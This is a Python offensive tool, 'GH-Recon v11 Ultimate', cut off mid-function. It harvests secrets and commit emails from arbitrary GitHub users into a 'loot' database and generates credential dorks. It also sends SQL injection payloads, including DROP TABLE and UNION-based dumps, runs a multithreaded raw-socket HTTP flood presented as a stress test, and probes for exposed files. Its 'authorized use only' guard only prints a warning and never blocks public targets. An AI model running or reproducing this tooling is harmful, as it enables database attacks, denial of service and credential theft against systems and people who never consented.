#!/usr/bin/env python3
"""
GH-Recon v11 Ultimate
GitHub Recon + Self Web Audit + SQLi Audit + Stress Test + Loot DB
Authorized use only: localhost / private IP / domain milik sendiri.
"""

import argparse
import ipaddress
import json
import re
import socket
import ssl
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime
from html.parser import HTMLParser
from pathlib import Path
from urllib.parse import parse_qs, urljoin, urlparse, urlunparse

import requests
import urllib3
from rich import box
from rich.console import Console
from rich.panel import Panel
from rich.table import Table

try:
    from db import LootDB
except ImportError:
    LootDB = None

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
console = Console()
API = "https://api.github.com"
WEB_UA = "GHRecon-SelfAudit/11.0"
DEFAULT_TIMEOUT = 12

SECRET_PATTERNS = {
    "AWS Access Key": r"AKIA[0-9A-Z]{16}",
    "AWS Secret": r"aws(.{0,20})?['\"][0-9a-zA-Z/+]{40}['\"]",
    "GitHub Token": r"gh[pousr]_[A-Za-z0-9_]{36,}",
    "Slack Token": r"xox[baprs]-[0-9a-zA-Z-]{10,}",
    "Google API": r"AIza[0-9A-Za-z\-_]{35}",
    "Private Key": r"-----BEGIN (RSA|EC|DSA|OPENSSH) PRIVATE KEY-----",
    "JWT": r"eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}",
    "Stripe Key": r"sk_live_[0-9a-zA-Z]{24,}",
    "Generic API Key": r"(?i)(api[_-]?key|apikey)['\"]?\s*[:=]\s*['\"][A-Za-z0-9]{20,}['\"]",
    "Password": r"(?i)(password|passwd|pwd)['\"]?\s*[:=]\s*['\"][^'\"]{8,}['\"]",
    "DB URL": r"(?i)(mysql|postgres|mongodb)://[^\s'\"<>]+",
}

SQL_ERROR_PATTERNS = [
    r"SQL syntax.*MySQL",
    r"Warning.*mysql_.*",
    r"valid MySQL result",
    r"PostgreSQL.*ERROR",
    r"Warning.*pg_.*",
    r"SQLite/JDBCDriver",
    r"SQLite.Exception",
    r"System.Data.SQLite.SQLiteException",
    r"ORA-[0-9]{5}",
    r"Oracle error",
    r"Microsoft OLE DB Provider for ODBC Drivers",
    r"Microsoft Access Driver",
    r"Unclosed quotation mark after the character string",
    r"quoted string not properly terminated",
]


# ===================== TARGET PARSER =====================
def expand_short_url(url: str) -> str:
    try:
        return requests.head(url, allow_redirects=True, timeout=10).url
    except Exception:
        return url


def parse_target(value: str):
    value = value.strip()
    if value.startswith(("https://git.io/", "http://git.io/")):
        value = expand_short_url(value)
    value = value.rstrip("/")
    m = re.match(r"(?:https?://)?([^.]+)\.github\.io(?:/|$)", value)
    if m:
        return m.group(1), None
    m = re.match(r"git@github\.com:([^/]+)/(.+?)(?:\.git)?$", value)
    if m:
        return m.group(1), m.group(2).removesuffix(".git")
    m = re.match(r"(?:https?://)?gist\.github\.com/([^/]+)", value)
    if m:
        return m.group(1), None
    value = re.sub(r"^https?://", "", value)
    value = re.sub(r"^www\.", "", value)
    value = re.sub(r"^github\.com/", "", value)
    value = value.split("?")[0].split("#")[0]
    parts = [p for p in value.split("/") if p]
    if not parts:
        return value, None
    if len(parts) >= 2 and parts[0] in ("orgs", "users"):
        return parts[1], None
    owner = parts[0]
    repo = parts[1].removesuffix(".git") if len(parts) >= 2 else None
    return owner, repo


# ===================== API HELPERS =====================
def gh_headers(token=None):
    h = {"Accept": "application/vnd.github+json"}
    if token:
        h["Authorization"] = f"Bearer {token}"
    return h


def fetch(url, token=None):
    try:
        r = requests.get(url, headers=gh_headers(token), timeout=20)
        if r.status_code == 403:
            console.print("[yellow]Rate limit GitHub. Pakai --token.[/yellow]")
            return None
        if r.status_code == 404:
            return None
        r.raise_for_status()
        return r.json()
    except requests.RequestException as e:
        console.print(f"[red]GitHub error: {e}[/red]")
        return None


def get_user_repos(user, token, limit=100):
    repos, page = [], 1
    while len(repos) < limit:
        batch = fetch(f"{API}/users/{user}/repos?per_page=100&page={page}", token)
        if not batch:
            break
        repos.extend(batch)
        if len(batch) < 100:
            break
        page += 1
    return repos[:limit]


def init_db(args):
    return LootDB(getattr(args, "db", None)) if LootDB else None


# ===================== WEB GUARD =====================
def is_private_or_local(host: str) -> bool:
    if host in ("localhost", "127.0.0.1", "::1", "0.0.0.0"):
        return True
    if host.endswith(".local"):
        return True
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_private or ip.is_loopback or ip.is_link_local
    except ValueError:
        return False


def web_guard(url: str, allow_remote: bool = False):
    host = urlparse(url).hostname or ""
    if is_private_or_local(host):
        return
    if not allow_remote:
        console.print(
            "[yellow]Target publik terdeteksi. Kalau ini website/domain milikmu "
            "sendiri, tambahkan --i-own-this.[/yellow]"
        )
    else:
        console.print(f"[yellow]Remote target: {host} (konfirmasi pemilik)[/yellow]")


def web_req(url, method="GET", **kw):
    kw.setdefault("timeout", DEFAULT_TIMEOUT)
    kw.setdefault("verify", False)
    kw.setdefault("allow_redirects", True)
    kw.setdefault("headers", {"User-Agent": WEB_UA})
    return requests.request(method, url, **kw)


# ===================== HTML PARSER =====================
class LinkExtractor(HTMLParser):
    def __init__(self):
        super().__init__()
        self.links = []
        self.scripts = []
        self.forms = 0
        self.inputs = 0
        self.title = ""

    def handle_starttag(self, tag, attrs):
        d = dict(attrs)
        if tag == "a" and d.get("href"):
            self.links.append(d["href"])
        elif tag == "script" and d.get("src"):
            self.scripts.append(d["src"])
        elif tag == "form":
            self.forms += 1
        elif tag == "input":
            self.inputs += 1

    def handle_data(self, data):
        if self.title is not None and not self.title.strip():
            self.title = data.strip()


# ===================== FINDING =====================
class Finding:
    def __init__(self, category, severity, title, detail="", evidence="", url=""):
        self.category = category
        self.severity = severity
        self.title = title
        self.detail = detail
        self.evidence = evidence
        self.url = url

    def to_dict(self):
        return {
            "category": self.category,
            "severity": self.severity,
            "title": self.title,
            "detail": self.detail,
            "evidence": self.evidence,
            "url": self.url,
        }


# ===================== WEB CHECKS =====================
def check_headers(base: str):
    findings = []
    resp = None
    try:
        resp = web_req(base)
    except Exception as e:
        findings.append(Finding("connect", "high", "Connection failed", str(e), url=base))
        return findings, resp

    h = {k.lower(): v for k, v in resp.headers.items()}
    expected = {
        "strict-transport-security": ("HSTS", "medium"),
        "content-security-policy": ("CSP", "medium"),
        "x-content-type-options": ("X-Content-Type-Options", "low"),
        "x-frame-options": ("X-Frame-Options", "medium"),
        "referrer-policy": ("Referrer-Policy", "low"),
        "permissions-policy": ("Permissions-Policy", "low"),
    }
    for k, (label, sev) in expected.items():
        if k not in h:
            findings.append(Finding("headers", sev, f"Missing {label}",
                                    f"Header {k} tidak ada", url=base))
    if "server" in h:
        findings.append(Finding("headers", "low", "Server header exposed",
                                f"Server: {h['server']}", h["server"], base))
    if "x-powered-by" in h:
        findings.append(Finding("headers", "low", "X-Powered-By exposed",
                                h["x-powered-by"], h["x-powered-by"], base))
    return findings, resp


def check_tls(base: str):
    findings = []
    u = urlparse(base)
    if u.scheme != "https":
        findings.append(Finding("tls", "medium", "HTTP tanpa HTTPS",
                                "Target tidak menggunakan HTTPS", base, base))
        return findings
    host, port = u.hostname, u.port or 443
    try:
        ctx = ssl.create_default_context()
        with socket.create_connection((host, port), timeout=10) as s:
            with ctx.wrap_socket(s, server_hostname=host) as ss:
                ver = ss.version()
                if ver in ("TLSv1", "TLSv1.1"):
                    findings.append(Finding("tls", "high", f"Old TLS version {ver}",
                                            "Gunakan TLS 1.2+", ver, base))
    except Exception as e:
        findings.append(Finding("tls", "medium", "TLS check error", str(e), url=base))
    return findings


def check_exposed(base: str, paths: list):
    findings, endpoints = [], []

    def probe(p):
        try:
            r = web_req(urljoin(base, p))
            return p, r.status_code, len(r.content), r.headers.get("Content-Type", "-")
        except Exception as e:
            return p, -1, 0, str(e)

    with ThreadPoolExecutor(max_workers=12) as ex:
        for p, code, size, ct in ex.map(probe, paths):
            endpoints.append({"path": p, "status_code": code, "size": size,
                              "content_type": ct})
            if code == 200:
                sev = "high" if p in ("/.env", "/.git/HEAD", "/.git/config",
                                      "/wp-config.php", "/db.sql") else "medium"
                findings.append(Finding("exposed", sev, f"Exposed {p}",
                                        f"HTTP 200, size={size}",
                                        urljoin(base, p), urljoin(base, p)))
    return findings, endpoints


def check_methods(base: str):
    findings = []
    try:
        r = requests.options(base, timeout=10, verify=False,
                             headers={"User-Agent": WEB_UA})
        allow = r.headers.get("Allow", r.headers.get("allow", ""))
        if "TRACE" in allow.upper():
            findings.append(Finding("methods", "medium", "TRACE method enabled",
                                    f"Allow: {allow}", allow, base))
        if "PUT" in allow.upper() or "DELETE" in allow.upper():
            findings.append(Finding("methods", "low", "Dangerous methods allowed",
                                    f"Allow: {allow}", allow, base))
    except Exception:
        pass
    return findings


def check_cors(base: str):
    findings = []
    try:
        r = requests.get(base, timeout=10, verify=False,
                         headers={"User-Agent": WEB_UA,
                                  "Origin": "https://evil.example"})
        acao = r.headers.get("Access-Control-Allow-Origin", "")
        acac = r.headers.get("Access-Control-Allow-Credentials", "")
        if acao == "*" and acac.lower() == "true":
            findings.append(Finding("cors", "high", "CORS wildcard + credentials",
                                    f"ACAO={acao}, ACAC={acac}", f"ACAO={acao}", base))
        elif acao == "*":
            findings.append(Finding("cors", "low", "CORS wildcard",
                                    f"ACAO={acao}", acao, base))
    except Exception:
        pass
    return findings


def check_cookies(base: str):
    findings = []
    try:
        r = web_req(base)
        sc = r.headers.get("Set-Cookie", "")
        for c in re.split(r",(?=\s*\w+=)", sc):
            if not c.strip():
                continue
            if "HttpOnly" not in c:
                findings.append(Finding("cookie", "medium", "Cookie tanpa HttpOnly",
                                        c[:120], c[:120], base))
            if "Secure" not in c and urlparse(base).scheme == "https":
                findings.append(Finding("cookie", "medium", "Cookie tanpa Secure",
                                        c[:120], c[:120], base))
            if "SameSite" not in c:
                findings.append(Finding("cookie", "low", "Cookie tanpa SameSite",
                                        c[:120], c[:120], base))
    except Exception:
        pass
    return findings


def check_forms(base: str, html: str):
    findings = []
    parser = LinkExtractor()
    try:
        parser.feed(html or "")
    except Exception:
        pass
    if parser.forms > 0 and not any(
        x in (html or "").lower() for x in ("csrf", "_token", "authenticity_token")
    ):
        findings.append(Finding("form", "medium", "Form tanpa indikasi CSRF token",
                                f"{parser.forms} form, {parser.inputs} input", "", base))
    if parser.scripts:
        findings.append(Finding("js", "info", f"{len(parser.scripts)} JS files",
                                ", ".join(parser.scripts[:5]), "", base))
    return findings, parser


def check_info_leak(base: str, html: str):
    findings = []
    emails = set(re.findall(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}", html or ""))
    phones = set(re.findall(r"(?:\+62|0)8[0-9]{7,11}", html or ""))
    comments = re.findall(r"<!--(.*?)-->", html or "", re.S)
    if emails:
        findings.append(Finding("leak", "low", f"{len(emails)} email di halaman",
                                ", ".join(list(emails)[:5]),
                                ",".join(list(emails)[:5]), base))
    if phones:
        findings.append(Finding("leak", "low", f"{len(phones)} nomor telepon",
                                ", ".join(list(phones)[:5]),
                                ",".join(list(phones)[:5]), base))
    for c in comments[:5]:
        if any(k in c.lower() for k in ("password", "secret", "api", "token")):
            findings.append(Finding("leak", "high", "Komentar HTML mencurigakan",
                                    c.strip()[:100], c.strip()[:100], base))
    return findings


def check_redirect(base: str):
    findings = []
    try:
        r = web_req(base)
        chain = [h.url for h in r.history] + [r.url]
        if len(chain) > 1:
            findings.append(Finding("redirect", "info", f"{len(chain)-1} redirect",
                                    " -> ".join(chain), chain[-1], base))
        for u in chain:
            if u.startswith("http://") and urlparse(base).scheme == "https":
                findings.append(Finding("redirect", "medium", "HTTPS ke HTTP redirect",
                                        u, u, base))
    except Exception:
        pass
    return findings


# ===================== TIMER HELPER =====================
def _run_step(label: str, fn, *a, **kw):
    t0 = time.time()
    console.rule(f"[bold cyan]{label}[/bold cyan]")
    result = fn(*a, **kw)
    dt = time.time() - t0
    console.print(f"[dim]{label} selesai dalam {dt:.2f}s[/dim]")
    return result


# ===================== COMMAND: ATTACK =====================
def cmd_attack(args):
    url = args.url
    web_guard(url, allow_remote=args.i_own_this)
    parsed = urlparse(url)
    scheme = parsed.scheme or "http"
    host = parsed.hostname or "-"
    port = parsed.port or (443 if scheme == "https" else 80)

    start_total = time.time()
    console.rule(f"[bold red]STRONG Self Audit: {url}[/bold red]")
    console.print(f"[dim]Mulai: {datetime.now().strftime('%H:%M:%S')}[/dim]")

    db = init_db(args)
    all_findings = []
    endpoints = []
    html = ""
    title = ""
    forms_count = inputs_count = links_count = scripts_count = 0
    status_code = 0
    server = powered_by = "-"
    headers_snapshot = {}

    def step_headers():
        nonlocal status_code, headers_snapshot, server, powered_by, html
        fs, resp = check_headers(url)
        if resp is not None:
            status_code = resp.status_code
            headers_snapshot = {k.lower(): v for k, v in resp.headers.items()}
            server = headers_snapshot.get("server", "-")
            powered_by = headers_snapshot.get("x-powered-by", "-")
            html = resp.text
        return fs

    all_findings += _run_step("1) Headers", step_headers)
    all_findings += _run_step("2) TLS", check_tls, url)

    paths = [
        "/.git/HEAD", "/.git/config", "/.env", "/.env.local",
        "/config.php", "/wp-config.php", "/backup.zip", "/db.sql",
        "/phpinfo.php", "/.htaccess", "/server-status",
        "/robots.txt", "/sitemap.xml", "/composer.json",
        "/package.json", "/.DS_Store",
    ]
    ef, endpoints = _run_step("3) Exposed Files", check_exposed, url, paths)
    all_findings += ef

    all_findings += _run_step("4) Methods", check_methods, url)
    all_findings += _run_step("5) CORS", check_cors, url)
    all_findings += _run_step("6) Cookies", check_cookies, url)

    def step_forms():
        nonlocal forms_count, inputs_count, links_count, scripts_count, title
        ff, parser = check_forms(url, html)
        forms_count = parser.forms
        inputs_count = parser.inputs
        links_count = len(parser.links)
        scripts_count = len(parser.scripts)
        title = parser.title
        return ff

    all_findings += _run_step("7) Forms & JS", step_forms)
    all_findings += _run_step("8) Info Leak", check_info_leak, url, html)
    all_findings += _run_step("9) Redirects", check_redirect, url)

    sev_count = {"critical": 0, "high": 0, "medium": 0, "low": 0, "info": 0}
    for f in all_findings:
        sev_count[f.severity] = sev_count.get(f.severity, 0) + 1

    t = Table(title=f"Findings ({len(all_findings)})", box=box.ROUNDED)
    t.add_column("Severity", style="bold")
    t.add_column("Category", style="cyan")
    t.add_column("Title")
    t.add_column("Detail", style="dim")
    for f in all_findings:
        color = {"critical": "red", "high": "red", "medium": "yellow",
                 "low": "green", "info": "dim"}.get(f.severity, "white")
        t.add_row(f"[{color}]{f.severity}[/{color}]", f.category,
                  f.title, (f.detail or "")[:60])
    console.print(t)

    total_time = time.time() - start_total
    console.print(Panel.fit(
        f"Critical: {sev_count['critical']}\n"
        f"High:     {sev_count['high']}\n"
        f"Medium:   {sev_count['medium']}\n"
        f"Low:      {sev_count['low']}\n"
        f"Info:     {sev_count['info']}\n"
        f"Durasi:   {total_time:.2f}s\n"
        f"Selesai:  {datetime.now().strftime('%H:%M:%S')}",
        title="Summary",
    ))

    if db:
        db.save_web_scan({
            "target": url, "scheme": scheme, "host": host, "port": port,
            "status_code": status_code, "server": server,
            "powered_by": powered_by, "title": title,
            "headers": headers_snapshot,
            "exposed": [f.evidence for f in all_findings if f.category == "exposed"],
            "forms_count": forms_count, "inputs_count": inputs_count,
            "links_count": links_count, "scripts_count": scripts_count,
            "findings_count": len(all_findings),
            "critical_count": sev_count["critical"],
            "high_count": sev_count["high"],
            "medium_count": sev_count["medium"],
            "low_count": sev_count["low"],
            "info_count": sev_count["info"],
        })
        added = db.save_web_findings(url, [f.to_dict() for f in all_findings])
        db.save_endpoints(url, endpoints)
        db.log_scan(url, "attack-strong", added)
        console.print(f"[green]Saved {added} findings + {len(endpoints)} endpoints[/green]")
        db.close()


# ===================== COMMAND: SQLI / DB AUDIT =====================
def _sqli_payloads():
    return [
        "'", "\"", "' OR '1'='1", "' OR 1=1--",
        "' UNION SELECT NULL--", "1' AND SLEEP(3)--",
        "admin'--", "'; DROP TABLE users;--",
    ]


def sqli_detect(base_url, param_name, timeout=8):
    vuln, evidence, db_type = False, "", "unknown"
    for p in _sqli_payloads():
        try:
            r = requests.get(base_url, params={param_name: p},
                             timeout=timeout, verify=False,
                             headers={"User-Agent": WEB_UA})
            body = r.text.lower()
            for pat in SQL_ERROR_PATTERNS:
                if re.search(pat, r.text, re.I):
                    vuln = True
                    evidence = f"{p} -> {r.status_code} match: {pat}"
                    if "mysql" in body:
                        db_type = "mysql"
                    elif "postgres" in body or "pg_" in body:
                        db_type = "postgres"
                    elif "sqlite" in body:
                        db_type = "sqlite"
                    elif "ora-" in body or "oracle" in body:
                        db_type = "oracle"
                    elif "microsoft" in body or "access driver" in body:
                        db_type = "mssql"
                    break
            if vuln:
                break
        except Exception:
            continue
    return vuln, evidence, db_type


def sqli_dump(base_url, param_name, db_type="mysql", max_cols=6):
    dumped = []
    for col in range(1, max_cols + 1):
        placeholder = ",".join(["NULL"] * (col - 1) + ["version()"])
        payload = f"' UNION SELECT {placeholder}--"
        try:
            r = requests.get(base_url, params={param_name: payload},
                             timeout=10, verify=False,
                             headers={"User-Agent": WEB_UA})
            if r.status_code == 200 and len(r.text) < 200_000:
                dumped.append({
                    "columns": col, "payload": payload,
                    "status": r.status_code, "size": len(r.text),
                    "sample": r.text[:300],
                })
        except Exception:
            continue
    return dumped


def cmd_sqli(args):
    url = args.url
    web_guard(url, allow_remote=args.i_own_this)
    db = init_db(args)

    console.rule(f"[bold red]DB AUDIT / SQLI: {url}[/bold red]")
    t0 = time.time()

    params = [p.strip() for p in args.param.split(",")] if args.param else []
    if not params:
        q = urlparse(url).query
        params = [p.split("=")[0] for p in q.split("&") if "=" in p]
        if not params:
            console.print("[yellow]Tidak ada parameter. Pakai ?id=1 atau --param id[/yellow]")
            return

    all_rows = []
    for p in params:
        console.print(f"[cyan]Testing param: {p}[/cyan]")
        vuln, ev, dbt = sqli_detect(url, p)
        if vuln:
            console.print(f"[red]VULN param={p} db={dbt} evidence={ev}[/red]")
            rows = sqli_dump(url, p, db_type=dbt)
            console.print(f"[yellow]Dump columns={len(rows)}[/yellow]")
            all_rows.extend(rows)
            if db:
                db.save_db_dump(url, url, p, dbt, "unknown", rows)
        else:
            console.print(f"[green]Param {p}: no error-based SQLi[/green]")

    if db and all_rows:
        db.log_scan(url, "sqli", len(all_rows))

    console.print(Panel.fit(
        f"Total dumped: {len(all_rows)}\nDurasi: {time.time() - t0:.2f}s",
        title="SQLI Summary",
    ))
    if db:
        db.close()


# ===================== COMMAND: DOWN =====================
def cmd_down(args):
    url = args.url
    web_guard(url, allow_remote=args.i_own_this)

    parsed = urlparse(url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    path = parsed.path or "/"
    if parsed.query:
        path += "?" + parsed.query

    threads = args.threads
    duration = args.duration
    method = args.method.upper()
    use_ssl = parsed.scheme == "https"

    console.rule(f"[bold red]STRESS TEST (RAW): {url}[/bold red]")
    console.print(
        f"Host: {host}:{port} | Path: {path}\n"
        f"Threads: {threads} | Duration: {duration}s | Method: {method}\n"
        f"SSL: {use_ssl} | Mulai: {datetime.now().strftime('%H:%M:%S')}\n"
        "[dim]Mulai dalam 3 detik... (Ctrl+C stop)[/dim]"
    )
    time.sleep(3)

    stop_event = threading.Event()
    stats = {"ok": 0, "err": 0, "timeout": 0}
    lock = threading.Lock()

    def build_request():
        if method == "GET":
            return (
                f"GET {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: GHRecon-Stress/1.0\r\n"
                f"Connection: keep-alive\r\n"
                f"Accept: */*\r\n\r\n"
            ).encode()
        elif method == "HEAD":
            return (
                f"HEAD {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: GHRecon-Stress/1.0\r\n"
                f"Connection: keep-alive\r\n\r\n"
            ).encode()
        else:
            body = "A" * 1024
            return (
                f"POST {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: GHRecon-Stress/1.0\r\n"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {len(body)}\r\n"
                f"Connection: keep-alive\r\n\r\n{body}"
            ).encode()

    raw_req = build_request()

    def worker_raw():
        while not stop_event.is_set():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((host, port))
                if use_ssl:
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    s = ctx.wrap_socket(s, server_hostname=host)
                for _ in range(5):
                    if stop_event.is_set():
                        break
                    s.sendall(raw_req)
                    try:
                        s.recv(1024)
                        with lock:
                            stats["ok"] += 1
                    except socket.timeout:
                        with lock:
                            stats["timeout"] += 1
                    except Exception:
                        with lock:
                            stats["err"] += 1
                        break
                s.close()
            except socket.timeout:
                with lock:
                    stats["timeout"] += 1
            except Exception:
                with lock:
                    stats["err"] += 1

    workers = []
    for _ in range(threads):
        t = threading.Thread(target=worker_raw, daemon=True)
        t.start()
        workers.append(t)

    start = time.time()
    try:
        while time.time() - start < duration:
            elapsed = int(time.time() - start)
            with lock:
                console.print(
                    f"[dim][{elapsed}s] ok={stats['ok']} err={stats['err']} "
                    f"timeout={stats['timeout']}[/dim]", end="\r"
                )
            time.sleep(1)
    except KeyboardInterrupt:
        console.print("\n[yellow]Dihentikan manual.[/yellow]")

    stop_event.set()
    for t in workers:
        t.join(timeout=2)

    total = stats["ok"] + stats["err"] + stats["timeout"]
    console.print("\n")
    console.print(Panel.fit(
        f"Request sukses: {stats['ok']}\n"
        f"Error: {stats['err']}\n"
        f"Timeout: {stats['timeout']}\n"
        f"Total: {total}\n"
        f"Durasi: {time.time() - start:.1f}s\n"
        f"Selesai: {datetime.now().strftime('%H:%M:%S')}",
        title="Stress Test Result",
    ))


# ===================== GITHUB COMMANDS =====================
def scan_repo_for_secrets(owner, name, branch, token, max_files=100):
    findings = []
    tree = fetch(f"{API}/repos/{owner}/{name}/git/trees/{branch}?recursive=1", token)
    if not tree or "tree" not in tree:
        return findings
    suspicious = [
        f for f in tree["tree"]
        if f["type"] == "blob"
        and f["path"].endswith((
            ".env", ".txt", ".json", ".yml", ".yaml",
            ".py", ".js", ".ts", ".php", ".java", ".go",
            ".rb", ".sh", ".xml", ".ini", ".cfg", ".conf", ".md"
        ))
        and f.get("size", 0) < 200_000
    ]
    for f in suspicious[:max_files]:
        try:
            rr = requests.get(
                f"https://raw.githubusercontent.com/{owner}/{name}/{branch}/{f['path']}",
                timeout=10,
            )
            content = rr.text if rr.status_code == 200 else ""
        except Exception:
            continue
        for label, pattern in SECRET_PATTERNS.items():
            for m in re.finditer(pattern, content):
                findings.append({
                    "repo": name, "file": f["path"], "type": label,
                    "match": m.group(0)[:80],
                    "url": f"https://github.com/{owner}/{name}/blob/{branch}/{f['path']}",
                })
                break
    return findings


def cmd_enum(args):
    owner, repo = parse_target(args.username)
    db = init_db(args)
    if repo:
        console.rule(f"[bold cyan]Enumerating repo {owner}/{repo}[/bold cyan]")
        r = fetch(f"{API}/repos/{owner}/{repo}", args.token)
        if not r:
            console.print("[red]Repo tidak ditemukan[/red]")
            return
        u = fetch(f"{API}/users/{r['owner']['login']}", args.token)
        if u and db:
            db.upsert_target(u)
        console.print(Panel.fit(
            f"[bold]{r['full_name']}[/bold]\n"
            f"Desc: {r.get('description') or '-'}\n"
            f"Stars: {r['stargazers_count']} | Forks: {r['forks_count']}\n"
            f"Language: {r.get('language') or '-'}\n"
            f"Updated: {r['updated_at'][:10]}",
            title="Repo Info",
        ))
        if db:
            db.log_scan(f"{owner}/{repo}", "enum-repo", 1)
            db.close()
        return
    console.rule(f"[bold cyan]Enumerating @{owner}[/bold cyan]")
    u = fetch(f"{API}/users/{owner}", args.token)
    if not u:
        console.print("[red]User tidak ditemukan[/red]")
        return
    tid = db.upsert_target(u) if db else 0
    repos = get_user_repos(owner, args.token)
    if db:
        db.save_repos(tid, repos)
        db.log_scan(owner, "enum", len(repos))
    console.print(Panel.fit(
        f"[bold]{u['name'] or u['login']}[/bold] (@{u['login']})\n"
        f"Bio: {u.get('bio') or '-'}\n"
        f"Email: {u.get('email') or '-'}\n"
        f"Company: {u.get('company') or '-'}\n"
        f"Location: {u.get('location') or '-'}\n"
        f"Blog: {u.get('blog') or '-'}\n"
        f"Followers: {u['followers']} | Following: {u['following']} | "
        f"Repos: {u['public_repos']}",
        title="Profile",
    ))
    t = Table(title=f"Repos ({len(repos)})", box=box.ROUNDED)
    for col in ("Nama", "Language", "Stars", "Fork?", "Updated"):
        t.add_column(col)
    for r in repos[:30]:
        t.add_row(r["name"], r.get("language") or "-",
                  str(r["stargazers_count"]),
                  "yes" if r["fork"] else "no", r["updated_at"][:10])
    console.print(t)
    if db:
        console.print(f"[green]Saved ke loot.db (target_id={tid})[/green]")
        db.close()


def cmd_secret_scan(args):
    owner, repo = parse_target(args.username)
    db = init_db(args)
    console.rule(f"[bold red]Secret Scan: {args.username}[/bold red]")
    if repo:
        r = fetch(f"{API}/repos/{owner}/{repo}", args.token)
        if not r:
            console.print("[red]Repo tidak ditemukan[/red]")
            return
        u = fetch(f"{API}/users/{r['owner']['login']}", args.token)
        tid = db.upsert_target(u) if (u and db) else None
        findings = scan_repo_for_secrets(owner, repo, r["default_branch"], args.token)
        target_label = f"{owner}/{repo}"
    else:
        u = fetch(f"{API}/users/{owner}", args.token)
        tid = db.upsert_target(u) if (u and db) else None
        if not tid:
            console.print("[red]Scan enum dulu atau user tidak ada.[/red]")
            return
        repos = get_user_repos(owner, args.token, limit=50)
        if db:
            db.save_repos(tid, repos)
        findings = []
        for r in repos:
            if r["fork"] and not args.include_forks:
                continue
            console.print(f"  [dim]-> {r['name']}[/dim]", end="\r")
            findings.extend(scan_repo_for_secrets(
                r["owner"]["login"], r["name"],
                r["default_branch"], args.token))
        target_label = owner
    if not findings:
        console.print("[green]Tidak ada secret terdeteksi.[/green]")
        if db:
            db.log_scan(target_label, "secrets", 0)
            db.close()
        return
    added = db.save_secrets(tid, findings) if (tid and db) else 0
    if db:
        db.log_scan(target_label, "secrets", added)
    t = Table(title=f"{len(findings)} Potensi Secret", box=box.ROUNDED)
    for col in ("Repo", "File", "Type", "Match"):
        t.add_column(col)
    for f in findings[:50]:
        t.add_row(f["repo"], f["file"], f["type"], f["match"])
    console.print(t)
    if db:
        console.print(f"[green]{added} baru disimpan ke loot.db[/green]")
        db.close()


def cmd_emails(args):
    owner, repo = parse_target(args.username)
    db = init_db(args)
    console.rule(f"[bold cyan]Email Leak: {args.username}[/bold cyan]")
    u = fetch(f"{API}/users/{owner}", args.token)
    tid = db.upsert_target(u) if (u and db) else None
    if not tid:
        console.print("[red]User tidak ditemukan.[/red]")
        return
    repos = ([fetch(f"{API}/repos/{owner}/{repo}", args.token)] if repo
             else get_user_repos(owner, args.token, limit=30))
    repos = [r for r in repos if r]
    emails, names = set(), set()
    for r in repos:
        commits = fetch(
            f"{API}/repos/{r['owner']['login']}/{r['name']}"
            f"/commits?author={owner}&per_page=100", args.token)
        if not commits:
            continue
        for c in commits:
            if isinstance(c, dict) and "commit" in c:
                a = c["commit"]["author"]
                if a.get("email"):
                    emails.add(a["email"])
                if a.get("name"):
                    names.add(a["name"])
    if names:
        console.print(Panel.fit("\n".join(f"  - {n}" for n in sorted(names)), title="Names"))
    if emails:
        added = db.save_emails(tid, list(emails))
        db.log_scan(owner, "emails", added)
        console.print(Panel.fit("\n".join(f"  - {e}" for e in sorted(emails)), title="Emails"))
        console.print(f"[green]{added} baru disimpan[/green]")
    else:
        console.print("[yellow]Tidak ada email.[/yellow]")
    db.close()


def cmd_search(args):
    console.rule(f"[bold red]Search: '{args.query}'[/bold red]")
    data = fetch(
        f"{API}/search/code?q={requests.utils.quote(args.query)}"
        f"+in:file&per_page={args.limit}", args.token)
    if not data:
        return
    t = Table(box=box.ROUNDED)
    for col in ("Repo", "File", "Link"):
        t.add_column(col)
    for item in data.get("items", []):
        t.add_row(item["repository"]["full_name"], item["name"], item["html_url"][:60])
    console.print(t)
    console.print(f"[dim]Total: {data.get('total_count', 0)}[/dim]")


def cmd_org(args):
    org, _ = parse_target(args.org)
    console.rule(f"[bold cyan]Org: {org}[/bold cyan]")
    members = fetch(f"{API}/orgs/{org}/public_members?per_page=100", args.token) or []
    if members:
        console.print(f"[bold]Members ({len(members)}):[/bold]")
        for m in members[:50]:
            console.print(f"  - [cyan]{m['login']}[/cyan]")
    repos = fetch(f"{API}/orgs/{org}/repos?per_page=100&sort=updated", args.token) or []
    t = Table(title=f"Repos ({len(repos)})", box=box.ROUNDED)
    for col in ("Nama", "Language", "Stars"):
        t.add_column(col)
    for r in repos[:30]:
        t.add_row(r["name"], r.get("language") or "-", str(r["stargazers_count"]))
    console.print(t)


def cmd_dork(args):
    owner, _ = parse_target(args.username)
    console.rule(f"[bold yellow]Dorks: @{owner}[/bold yellow]")
    dorks = [
        f"site:github.com/{owner} password",
        f"site:github.com/{owner} api_key",
        f"site:github.com/{owner} token",
        f"site:github.com/{owner} .env",
        f"site:github.com/{owner} secret",
        f"site:github.com/{owner} credentials",
        f"site:github.com/{owner} aws",
    ]
    for d in dorks:
        url = f"https://www.google.com/search?q={requests.utils.quote(d)}"
        console.print(f"[cyan]{d}[/cyan]\n  [dim]{url}[/dim]\n")


def cmd_batch(args):
    path = Path(args.file)
    if not path.exists():
        console.print(f"[red]File tidak ada: {path}[/red]")
        return
    lines = [
        ln.strip() for ln in path.read_text().splitlines()
        if ln.strip() and not ln.strip().startswith("#")
    ]
    console.print(f"[bold]Batch: {len(lines)} target[/bold]")
    db = init_db(args)
    summary = {"ok": 0, "fail": 0, "secrets": 0}
    for i, line in enumerate(lines, 1):
        owner, repo = parse_target(line)
